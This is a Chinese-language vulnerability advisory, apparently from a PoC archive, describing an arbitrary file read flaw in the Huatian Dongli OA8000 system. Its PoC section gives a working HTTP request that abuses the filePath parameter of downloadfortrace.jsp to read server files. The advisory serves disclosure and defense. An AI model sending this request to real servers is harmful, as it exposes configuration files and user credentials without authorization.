---
title: 华天动力OA8000 /OAapp/jsp/trace/downloadfortrace.jsp 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,HW-2025
vendor: 华天动力
product: 华天动力OA8000
published: '2025-07-03'
poc: Public
language: http
source: https://gobysec.net/updates#HuaTian
biupoc_url: https://poc.biu.life/ti/o3_pmD-cTag8t1yylGx0htiHY0nk2IDjKTCPW36P79Ykf92Gs08piRhQOoe2Lsv8pNDjs6R8OYFGOabQdog8tSatEmSXxX8CRQ-I4TKOUN4D9_2UFaAuopQqeHWWuxGxsQ
references:
- https://github.com/kk12-30/2025hvv
- https://nosec.org/m/share/5893.html
- https://nosec.org/m/share/5888.html
- https://cn-sec.com/archives/4294684.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2540697.html
---

# 华天动力OA8000 /OAapp/jsp/trace/downloadfortrace.jsp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o3_pmD-cTag8t1yylGx0htiHY0nk2IDjKTCPW36P79Ykf92Gs08piRhQOoe2Lsv8pNDjs6R8OYFGOabQdog8tSatEmSXxX8CRQ-I4TKOUN4D9_2UFaAuopQqeHWWuxGxsQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,HW-2025
- **影响产品**：华天动力OA8000
- **收录日期**：2025-07-03
- **PoC 状态**：Public

## 描述

华天动力OA8000 存在任意文件读取漏洞，攻击者可以通过访问特定的接口 /OAapp/jsp/trace/downloadfortrace.jsp并提供文件路径参数，读取服务器上的任意文件内容。该漏洞可能导致敏感信息泄露，如系统配置文件、用户凭据等。

## PoC

```http
GET /OAapp/jsp/trace/downloadfortrace.jsp?filePath=c:/windows/win.ini HTTP/1.1
```

独立文件：[`pocs/2025/2025_华天动力oa8000-oaapp-jsp-trace-downloadfortrace-jsp-文件读取漏洞.http`](../../pocs/2025/2025_华天动力oa8000-oaapp-jsp-trace-downloadfortrace-jsp-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#HuaTian
- https://github.com/kk12-30/2025hvv
- https://nosec.org/m/share/5893.html
- https://nosec.org/m/share/5888.html
- https://cn-sec.com/archives/4294684.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2540697.html
